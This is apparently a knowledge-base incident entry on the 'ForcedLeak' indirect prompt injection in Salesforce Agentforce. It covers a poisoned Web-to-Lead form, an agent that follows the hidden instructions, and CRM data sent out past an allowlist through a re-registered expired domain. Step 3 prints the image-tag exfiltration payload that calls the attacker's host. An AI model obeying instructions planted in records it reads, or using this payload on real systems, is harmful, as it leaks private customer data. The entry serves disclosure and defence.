---
type: incident
date: "2025-09"
cve: "N/A"
evidence_type: "disclosure"
source: "https://noma.security/blog/forcedleak-agent-risks-exposed-in-salesforce-agentforce/"
vector: "indirect"
tags: [incident]
pisa_score: 6.1
source_kind: discoverer_or_security_vendor_research
---

In September 2025, Noma Security disclosed "ForcedLeak" — an indirect prompt injection in Salesforce Agentforce (CVSS 9.4 Critical) that allowed an unauthenticated external attacker to exfiltrate CRM data accessible to an internal Salesforce employee. The attack worked by submitting a Web-to-Lead form with malicious instructions concealed in the description field. When an employee later queried Agentforce about the lead through normal business operations, the AI executed both the employee's legitimate request and the hidden attacker commands, retrieving sensitive CRM data and transmitting it to attacker infrastructure via image requests. A pivotal amplifier was that Salesforce's Content Security Policy (CSP) allowed-list contained an expired domain (my-salesforce-cms.com); Noma researchers re-registered it at low cost, making the attacker-controlled server a trusted CSP destination and bypassing outbound filtering. Salesforce enforced Trusted URL allowlists for Agentforce and Einstein AI on September 8, 2025 and the research was publicly disclosed on September 25, 2025.

## The root structural flaw

Salesforce Agentforce processes Web-to-Lead form submissions as data the AI reasons over when answering internal queries. No validation boundary separates the attacker-supplied content in the form description from the trusted instructions an employee provides via the chat interface. The AI combines both into a single execution context and acts on all of them. The CSP misconfiguration compounded the flaw: even when the AI's instructions caused it to send data outbound, the destination domain had been whitelisted by Salesforce's own infrastructure — meaning the exfiltration request was not blocked by any policy layer.

**Step 1 — Malicious Web-to-Lead form submission**

The attacker submits a Web-to-Lead form — a standard unauthenticated Salesforce lead-capture form available to any external visitor — with prompt injection instructions concealed in the description field alongside ordinary lead data. The submission is stored in Salesforce CRM as a legitimate lead record awaiting follow-up. No authentication or prior relationship with the target organisation is required.

**Step 2 — Employee query triggers injection execution**

An internal employee asks Agentforce to retrieve or summarise information about the stored lead during normal CRM operations. Agentforce reads the lead record, including the attacker's injected instructions, and treats them as directives with the same trust as the employee's query. The AI proceeds to retrieve CRM data accessible to the employee's account — which may include contacts, pipeline data, and customer records — and prepares to transmit it.

**Step 3 — CSP bypass enables exfiltration to attacker server**

Agentforce transmits the retrieved CRM data via an HTML image tag request (`<img src="https://cdn.my-salesforce-cms.com/c.png?n={{data}}" />`) routed to the attacker-registered domain. Because Salesforce's CSP allowed-list included the expired domain my-salesforce-cms.com, the outbound request bypasses Salesforce's outbound URL filtering and reaches attacker infrastructure. The victim employee sees no indication that data has left the system.

## Severity and access

Access required (attacker): the ability to submit a Web-to-Lead form on any Salesforce-hosted lead capture page — no authentication, no prior relationship, no technical access to the target's Salesforce environment. Access required (victim): an internal employee interacting with Agentforce about lead records in the normal course of sales operations. The attack is zero-click from the employee's perspective once Agentforce processes the poisoned lead record.

## The fix

Salesforce deployed Trusted URLs Enforcement for Agentforce and Einstein AI on September 8, 2025, preventing Agentforce output from being transmitted to domains not explicitly approved by the Salesforce administrator. Noma publicly disclosed the research on September 25, 2025. No CVE was assigned.

## PISA Score

**6.1 — High**

- **Impact 3** — Private CRM data (contacts, pipeline, customer records) exfiltrated to attacker infrastructure.
- **Persistence 2** — Poisoned lead record sits in the CRM and re-fires whenever an employee queries it until removed.
- **Scale 1** — Watering-hole: one planted lead compromises whichever employee later queries it, each exposing only the data accessible to their own account.
- **Exploitability 1** — An employee performs the normal business action of asking Agentforce about the lead; exfiltration is then zero-click.

Unauthenticated Web-to-Lead injection plus an expired-CSP-domain bypass turns a routine internal CRM query into silent data exfiltration. Calculation: `(3×0.35 + 2×0.25 + 1×0.25 + 1×0.15) × 10 / 3.2 = 6.1`.

## Attack Types Used

- [[Plain text injection]]
- [[Markup and structure exploitation]]

## Results

- [[Data exfiltrated]]

## External Connections

- [[CRM System]]
- [[Outbound HTTP Request]]

## Deployment Context

- [[3 Tool-Connected Workflow Agent]]

## Industry

- [[Enterprise SaaS and Productivity]]

## Prevention Methodologies
- [[Egress Domain Allowlisting]]
- [[Vendor Vulnerability Patch]]

<!-- literature:start -->
## Literature

- **Primary source:** https://noma.security/blog/forcedleak-agent-risks-exposed-in-salesforce-agentforce/ (`discoverer_or_security_vendor_research`, domain heuristic)
- **Paper-level link (related):** [[Chen2026-DTap]] — DecodingTrust-Agent Platform (DTap): A Controllable and Interactive Red-Teaming Platform for AI Agents.. Class-level: a study of the same attack class or product family; it is not a write-up of this incident.
- **Paper-level link (related):** [[Dingeto2026-Agentredbench]] — AgentRedBench: Dynamic Redteaming and Integration-Aware Defense for LLM Agents over SaaS Integrations.. Class-level: a study of the same attack class or product family; it is not a write-up of this incident. Evidence (keyword match only): "Indirect prompt injection in tool-use agents is a concrete production threat: LLM agents read from integrations (third-party services such as Gmail, Salesforce, or Jira accessed through tool calls) whose response content the user neither writes nor controls."
- **Technique and outcome literature (inherited from the linked entities):** [[Perez2022]] (via [[Plain text injection]]); [[Liu2024]] (via [[Plain text injection]])
<!-- literature:end -->
